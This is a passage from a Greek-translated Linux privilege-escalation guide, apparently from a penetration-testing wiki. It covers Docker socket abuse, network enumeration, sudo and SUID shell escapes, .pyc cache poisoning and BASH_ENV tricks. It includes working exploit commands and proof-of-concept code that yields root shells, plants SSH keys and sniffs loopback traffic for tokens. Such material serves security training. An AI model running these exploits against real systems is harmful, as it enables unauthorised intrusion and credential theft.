```bash
EXEC_ID=$(
  curl -s --unix-socket /var/run/docker.sock \
    -H "Content-Type: application/json" \
    -d '{"AttachStdout":true,"AttachStderr":true,"Tty":true,"Cmd":["sh","-lc","find /host/root -maxdepth 1 -type f"]}' \
    "http://localhost/v1.47/containers/${HELPER}/exec" \
  | tr -d '\n' \
  | sed -n 's/.*"Id":"\([^"]*\)".*/\1/p'
)
```

**Εκκίνηση της παρουσίας exec και ανάγνωση της εξόδου**

```bash
curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Detach":false,"Tty":true}' \
  "http://localhost/v1.47/exec/${EXEC_ID}/start"
```

Αυτό το μοτίβο είναι συνήθως πιο αξιόπιστο από την προσπάθεια χειροκίνητου χειρισμού της `attach` με τα `socat` ή `nc -U`. Μόλις μπορέσετε να δημιουργήσετε ένα βοηθητικό κοντέινερ με `/:/host`, μπορείτε να χρησιμοποιήσετε επιπλέον παρουσίες `exec` για να διαβάσετε αρχεία όπως το `/host/root/...`, να προσθέσετε κλειδιά SSH στον κατάλογο `/host/root/.ssh` ή να τροποποιήσετε αρχεία εκκίνησης του κεντρικού υπολογιστή.

### <span class="translation-source-anchor" id="others"></span>Άλλα

Σημειώστε ότι αν έχετε δικαιώματα εγγραφής στο Docker socket επειδή βρίσκεστε **μέσα στην ομάδα `docker`** , έχετε [**περισσότερους τρόπους να κλιμακώσετε τα προνόμιά σας**](../../user-information/interesting-groups-linux-pe/index.html#docker-group). Αν το [**Docker API ακούει σε μια θύρα, μπορείτε επίσης να το παραβιάσετε** ](../../../network-services-pentesting/2375-pentesting-docker.md#compromising).

Δείτε **περισσότερους τρόπους διαφυγής από κοντέινερ ή κατάχρησης περιβαλλόντων εκτέλεσης κοντέινερ για κλιμάκωση προνομίων** στις εξής ενότητες:


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="containerd-ctr-privilege-escalation"></span>Κλιμάκωση προνομίων μέσω Containerd (ctr)

Αν διαπιστώσετε ότι μπορείτε να χρησιμοποιήσετε την εντολή **`ctr`** , διαβάστε την ακόλουθη σελίδα, καθώς **ενδέχεται να μπορείτε να την εκμεταλλευτείτε για να κλιμακώσετε τα προνόμιά σας**:


{{#ref}}
../../containers-namespaces/containerd-ctr-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="runc-privilege-escalation"></span>Κλιμάκωση προνομίων μέσω **RunC**

Αν διαπιστώσετε ότι μπορείτε να χρησιμοποιήσετε την εντολή **`runc`** , διαβάστε την ακόλουθη σελίδα, καθώς **ενδέχεται να μπορείτε να την καταχραστείτε για να κλιμακώσετε τα προνόμιά σας**:


{{#ref}}
../../containers-namespaces/runc-privilege-escalation.md
{{#endref}}

## **D-Bus**

Το D-Bus είναι ένα εξελιγμένο **σύστημα επικοινωνίας μεταξύ διεργασιών (IPC)** , το οποίο επιτρέπει στις εφαρμογές να αλληλεπιδρούν αποτελεσματικά και να ανταλλάσσουν δεδομένα. Σχεδιασμένο με γνώμονα τα σύγχρονα συστήματα Linux, προσφέρει ένα ισχυρό πλαίσιο για διάφορες μορφές επικοινωνίας μεταξύ εφαρμογών.<sup>[[16]](#references)</sup>

Το σύστημα είναι ευέλικτο και υποστηρίζει βασικό IPC που βελτιώνει την ανταλλαγή δεδομένων μεταξύ διεργασιών, θυμίζοντας **βελτιωμένα UNIX domain sockets**. Επιπλέον, διευκολύνει τη μετάδοση συμβάντων ή σημάτων, προάγοντας την απρόσκοπτη ενσωμάτωση των στοιχείων του συστήματος. Για παράδειγμα, ένα σήμα από μια υπηρεσία Bluetooth για εισερχόμενη κλήση μπορεί να κάνει ένα πρόγραμμα αναπαραγωγής μουσικής να θέσει τη μουσική σε σίγαση, βελτιώνοντας την εμπειρία χρήσης. Επιπρόσθετα, το D-Bus υποστηρίζει ένα σύστημα απομακρυσμένων αντικειμένων, απλοποιώντας τα αιτήματα υπηρεσιών και τις κλήσεις μεθόδων μεταξύ εφαρμογών και διευκολύνοντας διαδικασίες που παραδοσιακά ήταν περίπλοκες.

Το D-Bus λειτουργεί με ένα **μοντέλο αποδοχής/απόρριψης**, διαχειριζόμενο τα δικαιώματα μηνυμάτων (κλήσεις μεθόδων, εκπομπές σημάτων κ.λπ.) βάσει της σωρευτικής επίδρασης των κανόνων πολιτικής που αντιστοιχούν. Αυτές οι πολιτικές καθορίζουν τις αλληλεπιδράσεις με το δίαυλο και ενδέχεται να επιτρέψουν κλιμάκωση προνομίων μέσω της εκμετάλλευσης αυτών των δικαιωμάτων.

Παρακάτω δίνεται ένα παράδειγμα τέτοιας πολιτικής στο `/etc/dbus-1/system.d/wpa_supplicant.conf`, το οποίο περιγράφει τα δικαιώματα του χρήστη root να κατέχει το `fi.w1.wpa_supplicant1`, να του στέλνει μηνύματα και να λαμβάνει μηνύματα από αυτό.

Οι πολιτικές χωρίς καθορισμένο χρήστη ή ομάδα ισχύουν καθολικά, ενώ οι πολιτικές του περιβάλλοντος «default» ισχύουν για όλους όσοι δεν καλύπτονται από άλλες συγκεκριμένες πολιτικές.

```xml
<policy user="root">
    <allow own="fi.w1.wpa_supplicant1"/>
    <allow send_destination="fi.w1.wpa_supplicant1"/>
    <allow send_interface="fi.w1.wpa_supplicant1"/>
    <allow receive_sender="fi.w1.wpa_supplicant1" receive_type="signal"/>
</policy>
```

**Μάθετε εδώ πώς να απαριθμήσετε και να εκμεταλλευτείτε μια επικοινωνία D-Bus:**


{{#ref}}
../../processes-crontab-systemd-dbus/d-bus-enumeration-and-command-injection-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="network"></span>**Δίκτυο**

Έχει πάντα ενδιαφέρον να απαριθμείτε το δίκτυο και να προσδιορίζετε τη θέση του μηχανήματος.

### <span class="translation-source-anchor" id="generic-enumeration"></span>Γενική απαρίθμηση

```bash
#Hostname, hosts and DNS
cat /etc/hostname /etc/hosts /etc/resolv.conf
dnsdomainname

#NSS resolution order (hosts file vs DNS)
grep -E '^(hosts|networks):' /etc/nsswitch.conf
getent hosts localhost

#Content of /etc/inetd.conf & /etc/xinetd.conf
cat /etc/inetd.conf /etc/xinetd.conf

#Interfaces
cat /etc/networks
(ifconfig || ip a)
(ip -br addr || ip addr show)

#Routes and policy routing (pivot paths)
ip route
ip -6 route
ip rule
ip route get 1.1.1.1

#L2 neighbours
(arp -e || arp -a || ip neigh)

#Neighbours
(arp -e || arp -a)
(route || ip n)

#L2 topology (VLANs/bridges/bonds)
ip -d link
bridge link 2>/dev/null

#Network namespaces (hidden interfaces/routes in containers)
ip netns list 2>/dev/null
ls /var/run/netns/ 2>/dev/null
nsenter --net=/proc/1/ns/net ip a 2>/dev/null

#Iptables rules
(timeout 1 iptables -L 2>/dev/null; cat /etc/iptables/* | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null)

#nftables and firewall wrappers (modern hosts)
sudo nft list ruleset 2>/dev/null
sudo nft list ruleset -a 2>/dev/null
sudo ufw status verbose 2>/dev/null
sudo firewall-cmd --state 2>/dev/null
sudo firewall-cmd --list-all 2>/dev/null

#Forwarding / asymmetric routing / conntrack state
sysctl net.ipv4.ip_forward net.ipv6.conf.all.forwarding net.ipv4.conf.all.rp_filter 2>/dev/null
sudo conntrack -L 2>/dev/null | head -n 20

#Files used by network services
lsof -i
```

Αν μια ενεργή εγγραφή στο `/etc/inetd.conf` εκτελεί το `telnetd` των GNU Inetutils ως root, ελέγξτε την έκδοση του διαμορφωμένου εκτελέσιμου αρχείου και τον τοπικό ακροατή, ακόμη κι αν η θύρα είναι δεσμευμένη μόνο στη διεπαφή loopback. Οι εκδόσεις GNU Inetutils από 1.9.3 έως και 2.7 είχαν μια [παράκαμψη ελέγχου ταυτότητας Telnet](https://seclists.org/oss-sec/2026/q1/89), κατά την οποία το `USER` που παρείχε ο πελάτης περνούσε στο `login -f` (CVE-2026-24061). Μια διεργασία ή μια συμβολοσειρά έκδοσης αποτελεί ένδειξη· επιβεβαιώστε την κατάσταση των ενημερώσεων κώδικα του προμηθευτή και την πραγματική υπηρεσία προτού θεωρήσετε ότι είναι εκτεθειμένη. Ο [οδηγός Telnet](../../../network-services-pentesting/pentesting-telnet.md) περιέχει περισσότερες λεπτομέρειες.

### <span class="translation-source-anchor" id="outbound-filtering-quick-triage"></span>Γρήγορη προκαταρκτική αξιολόγηση φιλτραρίσματος εξερχόμενης κίνησης

Αν ο κεντρικός υπολογιστής μπορεί να εκτελεί εντολές, αλλά οι συνδέσεις επιστροφής αποτυγχάνουν, διαχωρίστε γρήγορα το φιλτράρισμα DNS, μεταφοράς, διακομιστή μεσολάβησης και δρομολόγησης:

```bash
# DNS over UDP and TCP (TCP fallback often survives UDP/53 filters)
dig +time=2 +tries=1 @1.1.1.1 google.com A
dig +tcp +time=2 +tries=1 @1.1.1.1 google.com A

# Common outbound ports
for p in 22 25 53 80 443 587 8080 8443; do nc -vz -w3 example.org "$p"; done

# Route/path clue for 443 filtering
sudo traceroute -T -p 443 example.org 2>/dev/null || true

# Proxy-enforced environments and remote-DNS SOCKS testing
env | grep -iE '^(http|https|ftp|all)_proxy|no_proxy'
curl --socks5-hostname <ip>:1080 https://ifconfig.me
```

### <span class="translation-source-anchor" id="open-ports"></span>Ανοιχτές θύρες

Ελέγχετε πάντα τις υπηρεσίες δικτύου που εκτελούνται στο μηχάνημα και με τις οποίες δεν μπορέσατε να αλληλεπιδράσετε πριν αποκτήσετε πρόσβαση σε αυτό:

```bash
(netstat -punta || ss --ntpu)
(netstat -punta || ss --ntpu) | grep "127.0"
ss -tulpn
#Quick view of local bind addresses (great for hidden/isolated interfaces)
ss -tulpn | awk '{print $5}' | sort -u
```

Κατατάξτε τους ακροατές ανάλογα με τη διεύθυνση σύνδεσης:

- `0.0.0.0` / `[::]`: εκτεθειμένη σε όλες τις τοπικές διεπαφές.
- `127.0.0.1` / `::1`: μόνο τοπικά (καλοί υποψήφιοι για tunnel/forward).
- Συγκεκριμένες εσωτερικές IP (π.χ. `10.x`, `172.16/12`, `192.168.x`, `fe80::`): συνήθως είναι προσβάσιμες μόνο από εσωτερικά τμήματα δικτύου.

### <span class="translation-source-anchor" id="local-only-service-triage-workflow"></span>Ροή εργασίας για τη διερεύνηση τοπικά προσβάσιμων υπηρεσιών

Όταν παραβιάσετε έναν κεντρικό υπολογιστή, οι υπηρεσίες που είναι συνδεδεμένες στη διεύθυνση `127.0.0.1` συχνά γίνονται για πρώτη φορά προσβάσιμες από το shell σας. Μια γρήγορη τοπική διαδικασία είναι η εξής:

```bash
# 1) Find local listeners
ss -tulnp

# 2) Discover open localhost TCP ports
nmap -Pn --open -p- 127.0.0.1

# 3) Fingerprint only discovered ports
nmap -Pn -sV -p <ports> 127.0.0.1

# 4) Manually interact / banner grab
nc 127.0.0.1 <port>
printf 'HELP\r\n' | nc 127.0.0.1 <port>
```

### <span class="translation-source-anchor" id="linpeas-as-a-network-scanner-network-only-mode"></span>Το LinPEAS ως σαρωτής δικτύου (λειτουργία μόνο δικτύου)

Εκτός από τους τοπικούς ελέγχους PE, το linPEAS μπορεί να λειτουργήσει ως εξειδικευμένος σαρωτής δικτύου. Χρησιμοποιεί τα διαθέσιμα δυαδικά αρχεία στο `$PATH` (συνήθως `fping`, `ping`, `nc`, `ncat`) και δεν εγκαθιστά εργαλεία.

```bash
# Auto-discover subnets + hosts + quick ports
./linpeas.sh -t

# Host discovery in CIDR
./linpeas.sh -d 10.10.10.0/24

# Host discovery + custom ports
./linpeas.sh -d 10.10.10.0/24 -p 22,80,443

# Scan one IP (default/common ports)
./linpeas.sh -i 10.10.10.20

# Scan one IP with selected ports
./linpeas.sh -i 10.10.10.20 -p 21,22,80,443
```

Αν περάσετε το `-d`, το `-p` ή το `-i` χωρίς το `-t`, το linPEAS λειτουργεί ως καθαρός σαρωτής δικτύου (παραλείποντας τους υπόλοιπους ελέγχους κλιμάκωσης προνομίων).

### <span class="translation-source-anchor" id="sniffing"></span>Υποκλοπή κίνησης

Ελέγξτε αν μπορείτε να υποκλέψετε κίνηση δικτύου. Αν μπορείτε, ίσως καταφέρετε να αρπάξετε διαπιστευτήρια.

```
timeout 1 tcpdump
```

Γρήγοροι πρακτικοί έλεγχοι:

```bash
#Can I capture without full sudo?
which dumpcap && getcap "$(which dumpcap)"

#Find capture interfaces
tcpdump -D
ip -br addr
```

Το loopback (`lo`) είναι ιδιαίτερα πολύτιμο μετά την εκμετάλλευση, επειδή πολλές υπηρεσίες που είναι διαθέσιμες μόνο εσωτερικά εκθέτουν εκεί token/cookie/διαπιστευτήρια:

```bash
sudo tcpdump -i lo -s 0 -A -n 'tcp port 80 or 8000 or 8080' \
  | egrep -i 'authorization:|cookie:|set-cookie:|x-api-key|bearer|token|csrf'
```

Καταγράψτε τώρα, αναλύστε αργότερα:

```bash
sudo tcpdump -i any -s 0 -n -w /tmp/capture.pcap
tshark -r /tmp/capture.pcap -Y http.request \
  -T fields -e frame.time -e ip.src -e http.host -e http.request.uri
```

## <span class="translation-source-anchor" id="users"></span>Χρήστες

### <span class="translation-source-anchor" id="generic-enumeration-1"></span>Γενική απαρίθμηση

Ελέγξτε **ποιος** είστε, ποια **προνόμια** έχετε, ποιοι **χρήστες** υπάρχουν στα συστήματα, ποιοι μπορούν να κάνουν **σύνδεση** και ποιοι έχουν **προνόμια root:**

```bash
#Info about me
id || (whoami && groups) 2>/dev/null
#List all users
cat /etc/passwd | cut -d: -f1
#List users with console
cat /etc/passwd | grep "sh$"
#List superusers
awk -F: '($3 == "0") {print}' /etc/passwd
#Currently logged users
who
w
#Only usernames
users
#Login history
last | tail
#Last log of each user
lastlog2 2>/dev/null || lastlog

#List all users and their groups
for i in $(cut -d":" -f1 /etc/passwd 2>/dev/null);do id $i;done 2>/dev/null | sort
#Current user PGP keys
gpg --list-keys 2>/dev/null
```

### <span class="translation-source-anchor" id="big-uid"></span>Μεγάλο UID

Ορισμένες εκδόσεις Linux επηρεάζονταν από ένα σφάλμα που επέτρεπε σε χρήστες με **UID > INT_MAX** να κλιμακώσουν τα προνόμιά τους. Περισσότερες πληροφορίες: [εδώ](https://gitlab.freedesktop.org/polkit/polkit/issues/74), [εδώ](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh) και [εδώ](https://twitter.com/paragonsec/status/1071152249529884674).<sup>[[33]](#references)[[34]](#references)[[35]](#references)</sup>\
**Εκμεταλλευτείτε το** με: **`systemd-run -t /bin/bash`**

### <span class="translation-source-anchor" id="groups"></span>Ομάδες

Ελέγξτε αν είστε **μέλος κάποιας ομάδας** που θα μπορούσε να σας παραχωρήσει προνόμια root:


{{#ref}}
../../user-information/interesting-groups-linux-pe/
{{#endref}}

### <span class="translation-source-anchor" id="clipboard"></span>Πρόχειρο

Ελέγξτε αν υπάρχει κάτι ενδιαφέρον στο πρόχειρο (αν είναι δυνατόν)

```bash
if [ `which xclip 2>/dev/null` ]; then
    echo "Clipboard: "`xclip -o -selection clipboard 2>/dev/null`
    echo "Highlighted text: "`xclip -o 2>/dev/null`
  elif [ `which xsel 2>/dev/null` ]; then
    echo "Clipboard: "`xsel -ob 2>/dev/null`
    echo "Highlighted text: "`xsel -o 2>/dev/null`
  else echo "Not found xsel and xclip"
  fi
```

### <span class="translation-source-anchor" id="password-policy"></span>Πολιτική κωδικών πρόσβασης

```bash
grep "^PASS_MAX_DAYS\|^PASS_MIN_DAYS\|^PASS_WARN_AGE\|^ENCRYPT_METHOD" /etc/login.defs
```

### <span class="translation-source-anchor" id="known-passwords"></span>Γνωστοί κωδικοί πρόσβασης

Αν **γνωρίζετε κάποιον κωδικό πρόσβασης** του περιβάλλοντος, **δοκιμάστε να συνδεθείτε ως κάθε χρήστης** χρησιμοποιώντας τον κωδικό πρόσβασης.

### <span class="translation-source-anchor" id="su-brute"></span>Brute force με su

Αν δεν σας πειράζει να προκαλέσετε πολύ θόρυβο και υπάρχουν στον υπολογιστή τα δυαδικά αρχεία `su` και `timeout`, μπορείτε να δοκιμάσετε να κάνετε brute force σε χρήστες με το [su-bruteforce](https://github.com/carlospolop/su-bruteforce).\
Το [**Linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) με την παράμετρο `-a` δοκιμάζει επίσης να κάνει brute force σε χρήστες.

## <span class="translation-source-anchor" id="writable-path-abuses"></span>Καταχρήσεις εγγράψιμων διαδρομών PATH

### <span class="translation-source-anchor" id="path-1"></span>$PATH

Αν διαπιστώσετε ότι μπορείτε να **γράψετε σε κάποιον φάκελο του $PATH** , ενδέχεται να μπορέσετε να κλιμακώσετε τα προνόμιά σας **δημιουργώντας μια κερκόπορτα μέσα στον εγγράψιμο φάκελο** με το όνομα κάποιας εντολής που πρόκειται να εκτελεστεί από διαφορετικό χρήστη (ιδανικά τον root) και **δεν φορτώνεται από φάκελο που προηγείται** του εγγράψιμου φακέλου σας στο $PATH.

### <span class="translation-source-anchor" id="sudo-and-suid"></span>SUDO και SUID

Ενδέχεται να σας επιτρέπεται να εκτελείτε κάποια εντολή χρησιμοποιώντας το sudo ή να έχει οριστεί σε αυτήν το bit suid. Ελέγξτε το ως εξής:

```bash
sudo -l #Check commands you can execute with sudo
find / -perm -4000 2>/dev/null #Find all SUID binaries
```

Ορισμένες **μη αναμενόμενες εντολές σάς επιτρέπουν να διαβάζετε ή/και να γράφετε αρχεία ή ακόμη και να εκτελείτε μια εντολή**.<sup>[[8]](#references)</sup> Για παράδειγμα:

```bash
sudo awk 'BEGIN {system("/bin/sh")}'
sudo find /etc -exec sh -i \;
sudo tcpdump -n -i lo -G1 -w /dev/null -z ./runme.sh
sudo tar c a.tar -I ./runme.sh a
ftp>!/bin/sh
less>! <shell_comand>
```

### <span class="translation-source-anchor" id="nopasswd"></span>Χωρίς κωδικό πρόσβασης

Η διαμόρφωση του sudo ενδέχεται να επιτρέπει σε έναν χρήστη να εκτελεί κάποια εντολή με τα προνόμια άλλου χρήστη, χωρίς να γνωρίζει τον κωδικό πρόσβασης.

```
$ sudo -l
User demo may run the following commands on crashlab:
    (root) NOPASSWD: /usr/bin/vim
```

Σε αυτό το παράδειγμα, ο χρήστης `demo` μπορεί να εκτελέσει το `vim` ως `root`· έτσι, είναι πλέον πανεύκολο να αποκτήσει κέλυφος προσθέτοντας ένα κλειδί SSH στον κατάλογο του root ή καλώντας το `sh`.

```
sudo vim -c '!sh'
```

### <span class="translation-source-anchor" id="unquoted-bash-comparison-in-a-sudo-script"></span>Μη περιφραγμένη σύγκριση Bash σε σκριπτ sudo

Στο Bash, η δεξιά πλευρά του `[[ "$protected" == $candidate ]]` είναι ένα μοτίβο. Αν ένα σκριπτ sudo με δυνατότητα εκτέλεσης ως root συμπληρώνει το `candidate` από αρχείο που ελέγχει ο καλών, μια τιμή όπως `prefix*` μπορεί να αντιστοιχιστεί στην αρχή μιας προστατευμένης συμβολοσειράς. Οι διαφορετικές διαδρομές επιτυχίας και σφάλματος ενδέχεται τότε να αποκαλύψουν ένα oracle προθέματος. Περιβάλετε τη δεξιά πλευρά με εισαγωγικά (`[[ "$protected" == "$candidate" ]]`) όταν επιδιώκεται κυριολεκτική ισότητα. Ελέγξτε τα πραγματικά ορίσματα του sudo, την προέλευση των εισόδων και την παρατηρήσιμη συμπεριφορά των διακλαδώσεων, πριν θεωρήσετε ότι μια μη περιφραγμένη σύγκριση μπορεί να αποτελέσει αντικείμενο εκμετάλλευσης. Το [εγχειρίδιο του GNU Bash](https://www.gnu.org/software/bash/manual/html_node/Conditional-Constructs.html) ορίζει αυτήν τη συμπεριφορά των μοτίβων.

### <span class="translation-source-anchor" id="prusaslicer-project-files-under-sudo"></span>Αρχεία έργου PrusaSlicer μέσω sudo

Μια απεριόριστη παραχώρηση sudo με δικαιώματα root για το `prusaslicer` ή το `prusa-slicer` χρήζει ελέγχου, αν ο χρήστης που την επικαλείται μπορεί να επιλέξει το έργο `.3mf` που θα τεμαχιστεί. Ένα έργο μπορεί να περιέχει ένα σενάριο μετεπεξεργασίας που εκτελείται κατά την εξαγωγή G-code· ειδικά διαμορφωμένα έργα θα μπορούσαν να εκτελέσουν εντολές στο PrusaSlicer έως και την έκδοση 2.6.1 ([CVE-2023-47268](https://security-tracker.debian.org/tracker/CVE-2023-47268)). Πριν συμπεράνετε ότι είναι προσβάσιμο το όριο προνομίων, επιβεβαιώστε τον ενεργό κανόνα sudo, την έκδοση του δυαδικού αρχείου και τις ενημερώσεις κώδικα του προμηθευτή, την προέλευση του έργου και αν εκτελείται η σχετική διαδρομή εξαγωγής. Ένα σταθερό όρισμα έργου ή μια ενεργή πολιτική `NOEXEC` μπορεί να αλλάξει το αποτέλεσμα. Το ότι απλώς είναι εγκατεστημένος ο slicer δεν αποδεικνύει ότι υπάρχει διαδρομή κλιμάκωσης προνομίων.

### SETENV

Αυτή η οδηγία επιτρέπει στον χρήστη να **ορίσει μια μεταβλητή περιβάλλοντος** κατά την εκτέλεση κάποιου στοιχείου:

```bash
$ sudo -l
User waldo may run the following commands on admirer:
    (ALL) SETENV: /opt/scripts/admin_tasks.sh
```

Αυτό το παράδειγμα, **βασισμένο στο μηχάνημα Admirer του HTB**, ήταν **ευάλωτο** σε **υποκλοπή του PYTHONPATH** για τη φόρτωση αυθαίρετης βιβλιοθήκης Python κατά την εκτέλεση του σεναρίου ως root:

```bash
sudo PYTHONPATH=/dev/shm/ /opt/scripts/admin_tasks.sh
```

### <span class="translation-source-anchor" id="writable-__pycache__--pyc-poisoning-in-sudo-allowed-python-imports"></span>Δηλητηρίαση εγγράψιμου `__pycache__` / `.pyc` σε εισαγωγές Python που επιτρέπονται από sudo

Αν ένα **σενάριο Python που επιτρέπεται από το sudo** εισάγει μια λειτουργική μονάδα της οποίας ο κατάλογος πακέτου περιέχει έναν **εγγράψιμο `__pycache__`**, ίσως μπορέσετε να αντικαταστήσετε το αποθηκευμένο στην κρυφή μνήμη `.pyc` και να εκτελέσετε κώδικα ως προνομιούχος χρήστης κατά την επόμενη εισαγωγή.<sup>[[30]](#references)</sup>

- Γιατί λειτουργεί:
  - Η CPython αποθηκεύει τις κρυφές μνήμες bytecode στο `__pycache__/module.cpython-<ver>.pyc`.<sup>[[31]](#references)</sup>.
  - Ο διερμηνευτής επικυρώνει την **κεφαλίδα** (μαγικός αριθμός + μεταδεδομένα χρονικής σήμανσης/κατακερματισμού που συνδέονται με την πηγή) και, στη συνέχεια, εκτελεί το αντικείμενο κώδικα σε μορφή marshal που είναι αποθηκευμένο μετά από αυτήν την κεφαλίδα.
  - Αν μπορείτε να **διαγράψετε και να δημιουργήσετε ξανά** το αποθηκευμένο αρχείο επειδή ο κατάλογος είναι εγγράψιμος, μπορείτε και πάλι να αντικαταστήσετε ένα `.pyc` που ανήκει στον root αλλά δεν είναι εγγράψιμο.
- Τυπική διαδρομή:
  - Η εντολή `sudo -l` εμφανίζει ένα σενάριο ή wrapper Python που μπορείτε να εκτελέσετε ως root.
  - Αυτό το σενάριο εισάγει μια τοπική λειτουργική μονάδα από το `/opt/app/`, το `/usr/local/lib/...` κ.λπ.
  - Ο κατάλογος `__pycache__` της εισαγόμενης λειτουργικής μονάδας είναι εγγράψιμος από τον χρήστη σας ή από όλους.

Γρήγορη διερεύνηση:

```bash
sudo -l
find / -type d -name __pycache__ -writable 2>/dev/null
find / -type f -path '*/__pycache__/*.pyc' -ls 2>/dev/null
```

Αν μπορείτε να επιθεωρήσετε το προνομιούχο σενάριο, εντοπίστε τις εισαγόμενες λειτουργικές μονάδες και τη διαδρομή της κρυφής μνήμης τους:<sup>[[32]](#references)</sup>

```bash
grep -R "^import \\|^from " /opt/target/ 2>/dev/null
python3 - <<'PY'
import importlib.util
spec = importlib.util.find_spec("target_module")
print(spec.origin)
print(spec.cached)
PY
```

Διαδικασία εκμετάλλευσης:

1. Εκτελέστε μία φορά το σενάριο που επιτρέπεται από το sudo, ώστε η Python να δημιουργήσει το νόμιμο αρχείο κρυφής μνήμης, αν δεν υπάρχει ήδη.
2. Διαβάστε τα πρώτα 16 byte από το νόμιμο `.pyc` και χρησιμοποιήστε τα ξανά στο δηλητηριασμένο αρχείο.
3. Μεταγλωττίστε ένα αντικείμενο κώδικα-ωφέλιμου φορτίου, εφαρμόστε σε αυτό `marshal.dumps(...)`, διαγράψτε το αρχικό αρχείο κρυφής μνήμης και δημιουργήστε το ξανά με την αρχική κεφαλίδα και τον κακόβουλο bytecode σας.
4. Εκτελέστε ξανά το σενάριο που επιτρέπεται μέσω sudo, ώστε η εισαγωγή να εκτελέσει το ωφέλιμο φορτίο σας ως root.

Σημαντικές σημειώσεις:

- Η επαναχρησιμοποίηση της αρχικής κεφαλίδας είναι καθοριστική, επειδή η Python ελέγχει τα μεταδεδομένα της cache σε σχέση με το αρχείο πηγαίου κώδικα, όχι αν το σώμα του bytecode αντιστοιχεί πράγματι στον πηγαίο κώδικα.
- Αυτό είναι ιδιαίτερα χρήσιμο όταν το αρχείο πηγαίου κώδικα ανήκει στον root και δεν είναι εγγράψιμο, αλλά ο κατάλογος `__pycache__` που το περιέχει είναι.
- Τα `PYTHONDONTWRITEBYTECODE=1` και `python -B` εμποδίζουν την Python να γράφει νέα αρχεία `.pyc`· **δεν** την εμποδίζουν να φορτώνει μια ήδη έγκυρη cache που έχει αντικατασταθεί από επιτιθέμενο. Το κρίσιμο όριο είναι αν ένας χρήστης με χαμηλότερα προνόμια μπορεί να αντικαταστήσει μια cache που θα γίνει αποδεκτή κατά την εισαγωγή με αυξημένα προνόμια. Η Python ελέγχει τα μεταδεδομένα χρονοσήμανσης/μεγέθους ή κατακερματισμού πριν φορτώσει αποθηκευμένο bytecode. Δείτε την [αναφορά εισαγωγών της Python](https://docs.python.org/3.12/reference/import.html#cached-bytecode-invalidation) και την [τεκμηρίωση της γραμμής εντολών](https://docs.python.org/3.12/using/cmdline.html#envvar-PYTHONDONTWRITEBYTECODE).

Ελάχιστη μορφή απόδειξης εγκυρότητας:

```python
import marshal, pathlib, subprocess, tempfile

pyc = pathlib.Path("/opt/app/__pycache__/target.cpython-312.pyc")
header = pyc.read_bytes()[:16]
payload = "import os; os.system('cp /bin/bash /tmp/rbash && chmod 4755 /tmp/rbash')"

with tempfile.TemporaryDirectory() as d:
    src = pathlib.Path(d) / "x.py"
    src.write_text(payload)
    code = compile(src.read_text(), str(src), "exec")
    pyc.unlink()
    pyc.write_bytes(header + marshal.dumps(code))

subprocess.run(["sudo", "/opt/app/runner.py"])
```

Hardening:

- Βεβαιωθείτε ότι κανένας κατάλογος στη διαδρομή εισαγωγής της Python με αυξημένα προνόμια δεν είναι εγγράψιμος από χρήστες με χαμηλά προνόμια, συμπεριλαμβανομένου του `__pycache__`.
- Ελέγξτε την ιδιοκτησία και τα δικαιώματα των καταλόγων cache, καθώς και των υπαρχόντων αρχείων `.pyc`. Η απενεργοποίηση των εγγραφών bytecode μπορεί να περιορίσει τη δημιουργία νέων αρχείων cache, αλλά δεν εξουδετερώνει μια υπάρχουσα cache που μπορεί να αντικατασταθεί.
- Αντιμετωπίζετε τις εγγράψιμες τοπικές μονάδες Python και τους εγγράψιμους καταλόγους cache όπως θα αντιμετωπίζατε εγγράψιμα σενάρια κελύφους ή κοινόχρηστες βιβλιοθήκες που εκτελούνται από τον root.

### <span class="translation-source-anchor" id="bash_env-preserved-via-sudo-env_keep--root-shell"></span>Το BASH_ENV διατηρείται μέσω sudo env_keep → κέλυφος root

Αν το sudoers διατηρεί το `BASH_ENV` (π.χ. `Defaults env_keep+="ENV BASH_ENV"`), μπορείτε να αξιοποιήσετε τη συμπεριφορά εκκίνησης του Bash σε μη διαδραστική λειτουργία για να εκτελέσετε αυθαίρετο κώδικα ως root κατά την κλήση μιας επιτρεπόμενης εντολής.<sup>[[24]](#references)</sup>

- Γιατί λειτουργεί: Σε μη διαδραστικά κελύφη, το Bash αξιολογεί το `$BASH_ENV` και φορτώνει αυτό το αρχείο πριν εκτελέσει το σενάριο-στόχο. Πολλοί κανόνες sudo επιτρέπουν την εκτέλεση ενός σεναρίου ή ενός περιβλήματος κελύφους. Αν το sudo διατηρεί το `BASH_ENV`, το αρχείο σας φορτώνεται με προνόμια root.<sup>[[23]](#references)</sup>

- Requirements:
  - Ένας κανόνας sudo που μπορείτε να εκτελέσετε (οποιοσδήποτε στόχος καλεί το `/bin/bash` σε μη διαδραστική λειτουργία ή οποιοδήποτε σενάριο bash).
  - Το `BASH_ENV` περιλαμβάνεται στο `env_keep` (ελέγξτε με `sudo -l`).

- PoC:

```bash
cat > /dev/shm/shell.sh <<'EOF'
#!/bin/bash
/bin/bash
EOF
chmod +x /dev/shm/shell.sh
BASH_ENV=/dev/shm/shell.sh sudo /usr/bin/systeminfo   # or any permitted script/binary that triggers bash
# You should now have a root shell
```

- Hardening:
  - Αφαιρέστε τα `BASH_ENV` και `ENV` από το `env_keep` και προτιμήστε το `env_reset`.
  - Αποφύγετε τα περιβλήματα κελύφους για εντολές που επιτρέπονται μέσω sudo· χρησιμοποιήστε ελάχιστα δυαδικά αρχεία.
  - Εξετάστε την καταγραφή εισόδου/εξόδου του sudo και τη δημιουργία ειδοποιήσεων όταν χρησιμοποιούνται διατηρημένες μεταβλητές περιβάλλοντος.

### <span class="translation-source-anchor" id="terraform-via-sudo-with-preserved-home-env_reset"></span>Terraform μέσω sudo με διατηρημένο HOME (!env_reset)

